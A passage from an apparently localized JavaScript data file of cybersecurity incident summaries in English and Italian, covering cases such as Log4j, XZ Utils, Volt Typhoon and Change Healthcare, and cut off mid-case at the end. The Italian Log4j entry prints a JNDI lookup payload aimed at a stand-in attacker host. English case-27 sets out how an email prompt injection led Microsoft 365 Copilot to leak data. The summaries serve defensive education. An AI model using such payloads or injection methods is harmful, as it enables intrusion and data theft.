            <strong>CONTEXT:</strong> On 24 February 2022, the day Russia invaded Ukraine, tens of thousands of KA-SAT satellite modems across Europe were knocked offline. The EU attributed the attack to Russia in May 2022.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Initial Access:</strong> A misconfigured VPN appliance gave the attackers access to the trusted management segment of the KA-SAT network.</li>
                <li><strong>Execution:</strong> Legitimate management commands, pushed to modems en masse, deployed AcidRain (a MIPS wiper identified by SentinelOne) that overwrote their flash memory.</li>
                <li><strong>Collateral Damage:</strong> About 5,800 Enercon wind turbines in Central Europe, around 11 GW of capacity, lost remote monitoring and control.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Modems had to be physically replaced. The turbines kept generating in automatic mode, but many wind farms had no backup communication channel.<br><br>
            <strong>RESOLUTION:</strong> Enercon restored most turbines within weeks using new satellite modems and LTE links. Lessons: a single communications dependency is a single point of failure, and edge appliances are prime targets.
        `,
        "case-21": `
            <strong>CONTEXT:</strong> In February 2024 CISA, NSA and FBI (advisory AA24-038A) assessed with high confidence that the PRC state-sponsored group Volt Typhoon was pre-positioning in the IT networks of US critical infrastructure (communications, energy, transportation, water) to enable disruptive attacks in a crisis. Some footholds dated back at least five years.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Initial Access:</strong> Known or zero-day vulnerabilities in internet-facing network appliances.</li>
                <li><strong>Stealth:</strong> Living off the land: native tools such as wmic, netsh and ntdsutil instead of malware, with the Active Directory database (NTDS.dit) extracted through Volume Shadow Copies for full domain compromise.</li>
                <li><strong>Infrastructure:</strong> Traffic relayed through the KV-botnet, made of end-of-life SOHO routers that no longer received security patches.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> No destructive action observed, but persistent and hard-to-detect access aimed at lateral movement toward OT systems.<br><br>
            <strong>RESOLUTION:</strong> In January 2024 a court-authorized US operation disrupted the KV-botnet. Lessons: patch edge devices first, deploy phishing-resistant MFA, and centralize logs with behavioral baselines to spot abuse of legitimate tools.
        `,
        "case-22": `
            <strong>CONTEXT:</strong> Exposed in 2024 after breaches of major US carriers, Salt Typhoon is a China-backed espionage group. An August 2025 joint advisory from 13 countries described activity since at least 2021 in 80 countries, affecting over 200 US companies.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Initial Access:</strong> Known, unpatched flaws in edge devices rather than zero-days: Cisco IOS XE (CVE-2023-20198, CVE-2023-20273), Cisco Smart Install (CVE-2018-0171), Ivanti (CVE-2024-21887) and Palo Alto Networks (CVE-2024-3400).</li>
                <li><strong>Persistence:</strong> Long-lived access to backbone, provider-edge and customer-edge routers, with configuration changes that survive routine operations.</li>
                <li><strong>Objective:</strong> Collection of call records and communications, including access to lawful intercept (CALEA) systems used for court-authorized surveillance.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> One of the largest telecom espionage campaigns ever disclosed, extending to government, transportation, lodging and military networks.<br><br>
            <strong>RESOLUTION:</strong> The joint international advisory named three Chinese companies linked to the operations. Lessons: router configuration integrity checks, fast patching of edge devices, and end-to-end encryption for sensitive communications.
        `,
        "case-23": `
            <strong>CONTEXT:</strong> In February 2024 ALPHV/BlackCat affiliates hit Change Healthcare (UnitedHealth Group), which processes a large share of US health insurance claims.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Initial Access:</strong> On 12 February, compromised credentials were used on a Citrix remote-access portal that had no multi-factor authentication.</li>
                <li><strong>Dwell Time:</strong> Nine days of lateral movement and data exfiltration before the ransomware was deployed on 21 February.</li>
                <li><strong>Extortion:</strong> UnitedHealth paid a $22M ransom in Bitcoin; according to its CEO, the company did not get its data back.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Weeks of disruption for pharmacies, hospitals and claims processing. 192.7 million individuals affected: the largest healthcare breach ever reported in the US.<br><br>
            <strong>RESOLUTION:</strong> Congressional hearings followed, and UnitedHealth enabled MFA on all its external systems. Lessons: MFA on every remote-access surface and third-party risk management for critical vendors.
        `,
        "case-24": `
            <strong>CONTEXT:</strong> Critical flaw (CVSS 9.4) in Citrix NetScaler ADC and NetScaler Gateway, patched on 10 October 2023 but exploited as a zero-day since late August 2023.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Vulnerability:</strong> Unauthenticated buffer over-read that leaks appliance memory containing valid session tokens.</li>
                <li><strong>Exploitation:</strong> The attacker replays a stolen token to take over an already authenticated session: no password and no MFA prompt.</li>
                <li><strong>Post-Exploitation:</strong> LockBit 3.0 affiliates used the access to run scripts, move laterally and deploy ransomware.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Victims included Boeing Distribution and the US arm of ICBC, the world's largest bank. Thousands of appliances were still unpatched weeks after the fix.<br><br>
            <strong>RESOLUTION:</strong> Patch, then terminate all active and persistent sessions: the update alone does not invalidate tokens already stolen. A joint CISA/FBI #StopRansomware advisory shared IOCs provided by Boeing.
        `,
        "case-25": `
            <strong>CONTEXT:</strong> In January 2024 Volexity reported a China-nexus actor chaining two zero-days in Ivanti Connect Secure and Policy Secure VPN gateways. Mass exploitation by multiple actors followed within days.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Vulnerabilities:</strong> CVE-2023-46805 (authentication bypass, CVSS 8.2) and CVE-2024-21887 (command injection, CVSS 9.1), later joined by CVE-2024-21893 (SSRF).</li>
                <li><strong>Exploitation:</strong> Chained together, they give unauthenticated command execution on the appliance, used to drop webshells and steal credentials.</li>
                <li><strong>Scale:</strong> On 22 January 2024 Censys counted over 26,000 exposed gateways, 412 of them already backdoored.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Compromise of the very device meant to protect remote access. CISA warned that attackers might keep root-level persistence even after a factory reset.<br><br>
            <strong>RESOLUTION:</strong> CISA Emergency Directive 24-01 required federal agencies to mitigate, then disconnect and rebuild affected appliances. Lessons: treat edge appliances as high-value targets, with external integrity checks and rapid patching.
        `,
        "case-26": `
            <strong>CONTEXT:</strong> In 2017 attackers breached Equifax, one of the three US credit bureaus, through a public-facing dispute portal built on Apache Struts.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Vulnerability:</strong> CVE-2017-5638, an OGNL injection in Apache Struts disclosed and patched on 7 March 2017; DHS alerted Equifax the next day.</li>
                <li><strong>Failure:</strong> The patch was never applied to the ACIS dispute portal, which attackers began exploiting in mid-May 2017.</li>
                <li><strong>Detection Blind Spot:</strong> An expired certificate on a traffic-inspection device hid the encrypted exfiltration for 76 days, until it was renewed at the end of July.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Personal data of about 148 million Americans exposed, plus residents of the UK and Canada.<br><br>
            <strong>RESOLUTION:</strong> A settlement with the FTC, CFPB and US states worth up to $700 million; in 2020 the US indicted four members of China's military. Lessons: enforced patch SLAs, a complete asset inventory, and monitoring that cannot fail silently.
        `,
        "case-27": `
            <strong>CONTEXT:</strong> Found by Aim Labs in January 2025 and disclosed in June 2025: a critical flaw (CVSS 9.3) in Microsoft 365 Copilot that let an external attacker exfiltrate data with a single email, without any click from the victim.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Injection:</strong> Instructions hidden in an ordinary-looking email, worded as if addressed to the human reader to slip past Microsoft's cross-prompt injection (XPIA) classifiers.</li>
                <li><strong>Trigger:</strong> When the user later asks Copilot something related, retrieval pulls the email into the context next to privileged internal data: an 'LLM scope violation'.</li>
                <li><strong>Exfiltration:</strong> The model is induced to embed sensitive data in a link or image URL that the client loads automatically, delivering it to the attacker.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> No real-world exploitation was reported, but it proved that any agent reading untrusted content (email, web pages, documents) can be turned against its own user.<br><br>
            <strong>RESOLUTION:</strong> Microsoft fixed the flaw server-side in May 2025, with no customer action required. Lessons from the OWASP Top 10 for LLM Applications: treat retrieved content as untrusted, separate trust levels, and filter model output before rendering it.
        `
    },
    it: {
        "case-1": `
            <strong>CONTESTO:</strong> Attore state-sponsored (Corea del Nord) focalizzato sul finanziamento del regime eludendo le sanzioni internazionali attraverso furti finanziari e di criptovalute su larga scala.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Payload:</strong> Backdoor personalizzata 'Manuscrypt'.</li>
                <li><strong>Esecuzione:</strong> DLL Side-loading tramite binari legittimi firmati per eludere i sistemi EDR.</li>
                <li><strong>Infrastruttura C2:</strong> Rete proxy multi-livello per mascherare il traffico di esfiltrazione.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Centinaia di milioni di dollari rubati a livello globale (es. attacco alla Banca del Bangladesh, Ronin Network). Grave compromissione delle piattaforme DeFi.<br><br>
            <strong>RISOLUZIONE:</strong> Miglioramento dei protocolli di sicurezza della rete SWIFT, sanzioni internazionali e congelamento degli asset crittografici riciclati da parte delle task force globali.
        `,
        "case-2": `
            <strong>CONTESTO:</strong> Epidemia globale di ransomware del maggio 2017. Gli attaccanti hanno armato 'EternalBlue', un exploit sviluppato dalla NSA e trapelato tramite i Shadow Brokers.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Sfruttamento:</strong> Buffer overflow nel protocollo SMBv1 tramite pacchetti manipolati.</li>
                <li><strong>Propagazione:</strong> La backdoor DoublePulsar ha installato il payload diffondendolo automaticamente attraverso LAN e WAN.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Oltre 200.000 computer infettati in 150 paesi. Interruzione critica del sistema sanitario britannico (NHS), di FedEx e della logistica globale, causando danni per miliardi.<br><br>
            <strong>RISOLUZIONE:</strong> Un ricercatore (Marcus Hutchins) ha registrato un dominio "kill-switch" hardcoded nel codice, bloccando la diffusione. Microsoft ha rilasciato patch di emergenza fuori ciclo (KB4012598).
        `,
        "case-3": `
            <strong>CONTESTO:</strong> Maggio 2023, sfruttamento zero-day da parte della gang ransomware Cl0p contro MOVEit Transfer di Progress Software, una soluzione per il trasferimento sicuro di file (MFT).<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Iniezione:</strong> SQL Injection non autenticata (CVE-2023-34362) nell'endpoint 'moveitisapi.dll'.</li>
                <li><strong>Web Shell:</strong> Distribuzione di 'human2.aspx' per manipolare l'Azure Blob Storage.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Esfiltrazione di dati altamente sensibili che ha colpito oltre 60 milioni di individui e migliaia di enti governativi e aziendali in tutto il mondo.<br><br>
            <strong>RISOLUZIONE:</strong> Il vendor ha rilasciato patch di emergenza. Le organizzazioni hanno dovuto ruotare le credenziali degli account di servizio, i token SAS di Azure e analizzare i log IIS per rilevare le esfiltrazioni.
        `,
        "case-4": `
            <strong>CONTESTO:</strong> Scoperto nel 2010, si ritiene sia un'arma informatica congiunta USA-Israele volta a sabotare il programma di arricchimento nucleare dell'Iran.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Zero-Days:</strong> Ha utilizzato quattro vulnerabilità 0-day, inclusa la falla LNK (CVE-2010-2568).</li>
                <li><strong>Payload:</strong> Codice iniettato nei PLC Siemens Simatic S7-300, che ha alterato la velocità dei rotori delle centrifughe falsificando al contempo la telemetria mostrata agli operatori.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Ha distrutto fisicamente circa 1.000 centrifughe nucleari nell'impianto di Natanz, ritardando significativamente il programma nucleare. Ha cambiato per sempre il panorama della sicurezza ICS/OT.<br><br>
            <strong>RISOLUZIONE:</strong> Il codice è infine sfuggito al controllo finendo su internet. Siemens ha aggiornato i firmware dei PLC e le industrie hanno adottato rigide architetture OT "air-gapped" e zero-trust.
        `,
        "case-5": `
            <strong>CONTESTO:</strong> Attacco alla supply chain del luglio 2021. La gang REvil ha compromesso Kaseya VSA, uno strumento di monitoraggio remoto utilizzato dai Managed Service Providers (MSP).<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Vettore:</strong> Bypass dell'autenticazione ed esecuzione di comandi arbitrari sui server VSA.</li>
                <li><strong>Distribuzione:</strong> Ha inviato payload malevoli mascherati da "aggiornamenti software" legittimi, disabilitando Windows Defender tramite PowerShell.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Fino a 1.500 aziende a valle crittografate a livello globale. Enormi tempi di inattività operativa con una richiesta di riscatto iniziale di 70 milioni di dollari.<br><br>
            <strong>RISOLUZIONE:</strong> Kaseya ha spento immediatamente i server SaaS e ha distribuito patch. Una chiave di decrittazione universale è stata successivamente ottenuta tramite operazioni delle forze dell'ordine internazionali.
        `,
        "case-6": `
            <strong>CONTESTO:</strong> Disservizio IT globale del luglio 2024. Non un attacco informatico, ma un catastrofico fallimento nei test di QA da parte di CrowdStrike durante un aggiornamento di routine del sensore.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Errore Logico:</strong> L'aggiornamento del Channel File 291 conteneva una lettura di memoria fuori limite (riferimento a un puntatore nullo).</li>
                <li><strong>Kernel Panic:</strong> Poiché il sensore Falcon opera al Ring 0 (Kernel), la lettura non valida ha innescato un BugCheck immediato.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> 8,5 milioni di dispositivi Windows si sono bloccati in un loop di Blue Screen of Death (BSOD). Voli bloccati a livello globale, operazioni bancarie interrotte e ospedali paralizzati.<br><br>
            <strong>RISOLUZIONE:</strong> Ha richiesto un intervento manuale (avvio in modalità provvisoria per eliminare il file .sys corrotto). CrowdStrike ha successivamente revisionato completamente le proprie procedure di test e di rilascio scaglionato.
        `,
        "case-7": `
            <strong>CONTESTO:</strong> Attacco supply chain 2020 (attribuito al SVR russo). Infiltrazione nel processo di build della piattaforma SolarWinds Orion.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Backdoor:</strong> Codice malevolo 'SUNBURST' iniettato nella DLL legittima 'SolarWinds.Orion.Core.BusinessLayer.dll'.</li>
                <li><strong>Tecnica:</strong> Attacchi 'Golden SAML' per falsificare token di autenticazione e bypassare l'MFA, muovendosi lateralmente in ambienti cloud.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Compromissione di dozzine di agenzie governative USA e aziende Fortune 500. Esfiltrazione non rilevata per oltre 9 mesi.<br><br>
            <strong>RISOLUZIONE:</strong> Ricostruzione totale delle reti per le entità colpite. Direttive d'emergenza CISA per disconnettere le istanze Orion.
        `,
        "case-8": `
            <strong>CONTESTO:</strong> Scoperta a fine 2021 di una RCE critica nell'onnipresente libreria di logging Java Apache Log4j (CVE-2021-44228).<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Meccanismo:</strong> Iniezione JNDI tramite lookup LDAP/RMI nelle stringhe di log.</li>
                <li><strong>Exploit:</strong> L'attaccante invia un payload come <code>\${jndi:ldap://attacker.com/a}</code> per innescare l'esecuzione di codice remoto senza autenticazione.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Miliardi di dispositivi enterprise e servizi cloud colpiti (AWS, iCloud). Scansioni e sfruttamento di massa immediati da parte di threat actor.<br><br>
            <strong>RISOLUZIONE:</strong> Patching di emergenza globale a Log4j 2.17.1+. Implementazione diffusa di regole WAF per bloccare i pattern di lookup JNDI.
        `,
        "case-9": `
            <strong>CONTESTO:</strong> Spyware avanzato zero-click sviluppato da NSO Group, ampiamente utilizzato per la sorveglianza di giornalisti, attivisti e leader mondiali.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Vettore:</strong> Exploit zero-click mirati a iMessage (FORCEDENTRY - CVE-2021-30860) e WhatsApp.</li>
                <li><strong>Exploit:</strong> PDF malformato che utilizzava la compressione JBIG2 per innescare un integer overflow in CoreGraphics.</li>
                <li><strong>Capacità:</strong> Accesso completo a microfono, fotocamera, GPS e messaggi criptati (bypassando la crittografia end-to-end).</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Violazioni globali dei diritti umani. Significative ripercussioni diplomatiche ed esposizione di vasti programmi di sorveglianza statale.<br><br>
            <strong>RISOLUZIONE:</strong> Apple e Google hanno implementato difese avanzate a livello hardware (es. Lockdown Mode). NSO Group è stata inserita nella Entity List degli USA.
        `,
        "case-10": `
            <strong>CONTESTO:</strong> Attacco ransomware del maggio 2021 da parte del gruppo DarkSide al più grande oleodotto degli Stati Uniti.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Ingresso:</strong> Credenziali di un account VPN legacy compromesse (scoperte in precedenti violazioni di dati) prive di MFA.</li>
                <li><strong>Cifratura:</strong> Sistemi IT e di fatturazione colpiti, costringendo a uno spegnimento operativo proattivo della rete OT per prevenire la diffusione.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Acquisti dettati dal panico e carenza di carburante in tutta la costa orientale degli Stati Uniti. L'azienda ha pagato un riscatto di 4,4 milioni di dollari in Bitcoin.<br><br>
            <strong>RISOLUZIONE:</strong> L'FBI ha recuperato con successo una parte significativa del riscatto. Emissione di ordini esecutivi negli Stati Uniti per normative di sicurezza più severe per gli oleodotti.
        `,
        "case-11": `
            <strong>CONTESTO:</strong> Gruppo di threat actor adolescenti altamente capace che ha violato con successo importanti aziende tecnologiche utilizzando un'ingegneria sociale aggressiva.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Vettore:</strong> SIM swapping, acquisto di token di sessione e corruzione di insider.</li>
                <li><strong>Esecuzione:</strong> Attacchi di "MFA fatigue" (invio massivo di richieste 2FA fino all'approvazione dell'utente) e ingegneria sociale sull'helpdesk per ottenere l'accesso iniziale.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Esfiltrazione di codice sorgente proprietario da NVIDIA, Microsoft (Bing/Cortana), Samsung e Okta.<br><br>
            <strong>RISOLUZIONE:</strong> Operazione internazionale delle forze dell'ordine che ha portato all'arresto di membri chiave nel Regno Unito e in Brasile. Maggiore attenzione del settore all'MFA resistente al phishing (FIDO2).
        `,
        "case-12": `
            <strong>CONTESTO:</strong> Tendenza in forte aumento di massicci furti finanziari mirati alle vulnerabilità nei protocolli Web3 e nei bridge cross-chain.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Vulnerabilità:</strong> Errori logici negli smart contract, chiavi private dei validatori dei bridge compromesse e attacchi "flash loan" che manipolano gli oracoli di prezzo.</li>
                <li><strong>Esecuzione:</strong> Gli aggressori sfruttano bug degli smart contract per prosciugare pool di liquidità o coniare token non autorizzati.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Miliardi di dollari persi ogni anno (es. Ronin Network $625M, Poly Network $610M). Grave destabilizzazione degli ecosistemi DeFi.<br><br>
            <strong>RISOLUZIONE:</strong> Maggiore dipendenza da rigorosi audit degli smart contract, bug bounty e implementazione di reti di validatori decentralizzate.
        `,
        "case-13": `
            <strong>CONTESTO:</strong> Operazione Cronos (2024), una task force multinazionale delle forze dell'ordine che ha smantellato l'infrastruttura di LockBit, il RaaS più prolifico al mondo.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Payload:</strong> LockBit Black (v3.0) che utilizzava crittografia rapida multi-thread e tecniche living-off-the-land (LotL).</li>
                <li><strong>Smantellamento:</strong> NCA e FBI hanno compromesso l'ambiente di amministrazione primario di LockBit, sequestrando codice sorgente, chiavi di decrittazione e dati degli affiliati.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Interruzione di migliaia di potenziali attacchi. Colpo durissimo all'ecosistema RaaS e alla fiducia degli affiliati.<br><br>
            <strong>RISOLUZIONE:</strong> Rilascio di uno strumento di decrittazione gratuito per le vittime. Incriminazioni e sanzioni contro i principali operatori LockBit a livello globale.
        `,
        "case-14": `
            <strong>CONTESTO:</strong> Scoperta nel 2024 di un attacco supply chain pluriennale altamente sofisticato mirato alla libreria di compressione dati XZ Utils (CVE-2024-3094).<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Ingegneria Sociale:</strong> Il threat actor 'Jia Tan' ha ottenuto lo status di maintainer nel corso di diversi anni attraverso contributi persistenti.</li>
                <li><strong>Payload:</strong> Backdoor offuscata iniettata nel processo di build, che modificava <code>liblzma</code> per intercettare le connessioni SSH.</li>
                <li><strong>Esecuzione:</strong> Permetteva agli aggressori di eseguire codice arbitrario via SSH utilizzando una chiave privata specifica prima dell'autenticazione.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Scongiurata una catastrofica backdoor globale nelle principali distribuzioni Linux (Debian, Ubuntu, Fedora).<br><br>
            <strong>RISOLUZIONE:</strong> Scoperta casualmente da un ingegnere Microsoft che analizzava la latenza SSH. Rollback immediato delle versioni di XZ Utils in tutte le distribuzioni Linux.
        `,
        "case-15": `
            <strong>CONTESTO:</strong> L'incombente crisi crittografica ('Q-Day') in cui i Computer Quantistici Crittograficamente Rilevanti (CRQC) violeranno l'attuale crittografia a chiave pubblica.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Minaccia:</strong> L'algoritmo di Shor in esecuzione su un CRQC può fattorizzare grandi numeri interi e risolvere il logaritmo discreto, rendendo obsoleti RSA, ECC e Diffie-Hellman.</li>
                <li><strong>Strategia:</strong> Gli stati-nazione stanno impiegando tattiche 'Harvest Now, Decrypt Later' (HNDL), immagazzinando traffico crittografato per la decrittazione futura.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Compromissione totale di comunicazioni sicure, firme digitali e dati crittografati storici.<br><br>
            <strong>RISOLUZIONE:</strong> Standardizzazione NIST degli algoritmi di Post-Quantum Cryptography (PQC) (es. Kyber, Dilithium). Spinta globale per l'agilità crittografica nei sistemi aziendali.
        `,
        "case-16": `
            <strong>CONTESTO:</strong> Il 23 dicembre 2015 alcune intrusioni in tre società regionali di distribuzione ucraine (oblenergo) hanno lasciato senza corrente circa 225.000 utenti per un periodo da una a sei ore. L'operazione è attribuita a Sandworm (GRU russo).<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Accesso Iniziale:</strong> Email di spear-phishing con documenti Office contenenti macro che installavano BlackEnergy3, mesi prima dell'attacco.</li>
                <li><strong>Esecuzione:</strong> Le credenziali VPN rubate hanno dato accesso alla rete SCADA; gli attaccanti hanno usato le HMI degli operatori stessi per aprire gli interruttori da remoto.</li>
                <li><strong>Ostacolo al Ripristino:</strong> Un firmware malevolo ha reso inutilizzabili i convertitori seriale-Ethernet nelle sottostazioni, KillDisk ha cancellato le workstation e i call center sono stati sommersi da un denial of service telefonico.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Fino a sei ore di blackout in pieno inverno. Le società hanno dovuto passare al funzionamento manuale, mandando squadre nelle sottostazioni.<br><br>
            <strong>RISOLUZIONE:</strong> Indagine congiunta statunitense (ICS-CERT, NERC E-ISAC, SANS). Lezioni: MFA sugli accessi remoti, segmentazione IT/OT ed esercitazioni di funzionamento manuale nella risposta agli incidenti.
        `,
        "case-17": `
            <strong>CONTESTO:</strong> Il 17 dicembre 2016 una sottostazione di trasmissione vicino a Kiev è stata disalimentata, togliendo per circa un'ora la corrente a circa un quinto dei consumi della capitale. Il malware è stato analizzato da ESET (Industroyer) e Dragos (CrashOverride) ed è attribuito a Sandworm.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Payload:</strong> Quattro moduli di protocollo (IEC 60870-5-101, IEC 60870-5-104, IEC 61850, OPC DA) inviano comandi legittimi a sezionatori e interruttori: nessun exploit necessario.</li>
                <li><strong>Automazione:</strong> Un launcher avvia l'attacco a data e ora prestabilite; un modulo wiper cancella poi i file per rallentare il ripristino.</li>
                <li><strong>Sabotaggio delle Protezioni:</strong> Uno strumento DoS sfrutta CVE-2015-5374 per rendere non responsivi i relè di protezione Siemens SIPROTEC.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Un'interruzione breve, ma la prova che gli attacchi alla rete elettrica si possono automatizzare e riutilizzare contro qualsiasi operatore che usi questi protocolli standard.<br><br>
            <strong>RISOLUZIONE:</strong> Gli operatori hanno ripristinato il servizio passando al controllo manuale. Un successore, Industroyer2, è stato individuato e bloccato in Ucraina nell'aprile 2022. Lezioni: monitorare il traffico dei protocolli OT alla ricerca di comandi anomali e mantenere aggiornato il firmware dei relè.
        `,
        "case-18": `
            <strong>CONTESTO:</strong> Nel 2017 gli attaccanti sono arrivati al Safety Instrumented System (SIS) Triconex di Schneider Electric di un impianto petrolchimico in Arabia Saudita. Errori nel loro codice hanno fatto scattare l'arresto di sicurezza dell'impianto a giugno e di nuovo ad agosto 2017, rivelando l'intrusione.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Accesso:</strong> Phishing per l'accesso iniziale, poi movimento laterale dall'IT all'OT; gli attori sono rimasti dentro quasi un anno prima di raggiungere la workstation di ingegneria del SIS.</li>
                <li><strong>Payload:</strong> Un framework camuffato da strumento Triconex legittimo ha caricato una backdoor in memoria nel firmware dei controllori di sicurezza.</li>
                <li><strong>Debolezza Sfruttata:</strong> Il selettore a chiave fisico dei controllori era rimasto in modalità PROGRAM, permettendo di modificare da remoto la logica di sicurezza.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Due arresti non pianificati. Il vero pericolo: un SIS disattivato insieme a un attacco al processo avrebbe potuto causare esplosioni o rilasci tossici.<br><br>
            <strong>RISOLUZIONE:</strong> Gli USA hanno attribuito gli strumenti all'istituto di ricerca russo TsNIIKhM, sanzionandolo nel 2020. Lezioni: tenere i controllori SIS in modalità RUN, isolare le reti di sicurezza e monitorare le workstation di ingegneria.
        `,
        "case-19": `
            <strong>CONTESTO:</strong> Il 27 giugno 2017 un aggiornamento compromesso di M.E.Doc, software di contabilità fiscale ucraino, ha rilasciato NotPetya. Dall'Ucraina si è propagato alle multinazionali di tutto il mondo. USA e Regno Unito lo hanno attribuito all'intelligence militare russa (GRU) nel 2018.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Accesso Iniziale:</strong> Compromissione della supply chain del meccanismo di aggiornamento di M.E.Doc.</li>
                <li><strong>Propagazione:</strong> Exploit SMB EternalBlue ed EternalRomance, più credenziali rubate riutilizzate tramite PsExec e WMI: anche le macchine completamente aggiornate venivano infettate.</li>
                <li><strong>Payload:</strong> Cifra la tabella dei file del disco e mostra una richiesta di riscatto, ma nessun recupero era possibile: di fatto, un wiper.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Oltre 10 miliardi di dollari di danni stimati (Maersk, Merck, FedEx/TNT, Mondelez, Saint-Gobain). Solo Merck ha dichiarato perdite per circa 870 milioni di dollari.<br><br>
            <strong>RISOLUZIONE:</strong> Nel 2020 gli USA hanno incriminato sei ufficiali dell'Unità GRU 74455 (Sandworm). Lezioni: trattare gli aggiornamenti software come rischio di supply chain, segmentare le reti piatte e mantenere backup offline.
        `,
        "case-20": `
            <strong>CONTESTO:</strong> Il 24 febbraio 2022, giorno dell'invasione russa dell'Ucraina, decine di migliaia di modem satellitari KA-SAT in tutta Europa sono andati offline. L'UE ha attribuito l'attacco alla Russia nel maggio 2022.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Accesso Iniziale:</strong> Un'appliance VPN configurata male ha dato agli attaccanti accesso al segmento di gestione fidato della rete KA-SAT.</li>
                <li><strong>Esecuzione:</strong> Comandi di gestione legittimi, inviati in massa ai modem, hanno distribuito AcidRain (un wiper MIPS individuato da SentinelOne) che ne ha sovrascritto la memoria flash.</li>
                <li><strong>Danni Collaterali:</strong> Circa 5.800 turbine eoliche Enercon in Europa centrale, per circa 11 GW di potenza, hanno perso il monitoraggio e il controllo remoto.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> I modem sono stati sostituiti fisicamente. Le turbine hanno continuato a produrre in modalità automatica, ma molti parchi eolici non avevano un canale di comunicazione di riserva.<br><br>
            <strong>RISOLUZIONE:</strong> Enercon ha ripristinato la maggior parte delle turbine in poche settimane con nuovi modem satellitari e collegamenti LTE. Lezioni: un'unica dipendenza di comunicazione è un single point of failure, e le appliance perimetrali sono bersagli privilegiati.
        `,
        "case-21": `
            <strong>CONTESTO:</strong> Nel febbraio 2024 CISA, NSA e FBI (advisory AA24-038A) hanno valutato con alta confidenza che il gruppo Volt Typhoon, sponsorizzato dallo stato cinese, si stava posizionando nelle reti IT delle infrastrutture critiche statunitensi (comunicazioni, energia, trasporti, acqua) per poter lanciare attacchi distruttivi in caso di crisi. Alcuni punti d'appoggio risalivano ad almeno cinque anni prima.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Accesso Iniziale:</strong> Vulnerabilità note o zero-day nelle appliance di rete esposte su internet.</li>
                <li><strong>Furtività:</strong> Living off the land: strumenti nativi come wmic, netsh e ntdsutil al posto del malware, con il database di Active Directory (NTDS.dit) estratto tramite Volume Shadow Copy per compromettere l'intero dominio.</li>
                <li><strong>Infrastruttura:</strong> Traffico instradato attraverso la KV-botnet, composta da router SOHO a fine vita che non ricevevano più aggiornamenti di sicurezza.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Nessuna azione distruttiva osservata, ma un accesso persistente e difficile da rilevare, finalizzato al movimento laterale verso i sistemi OT.<br><br>
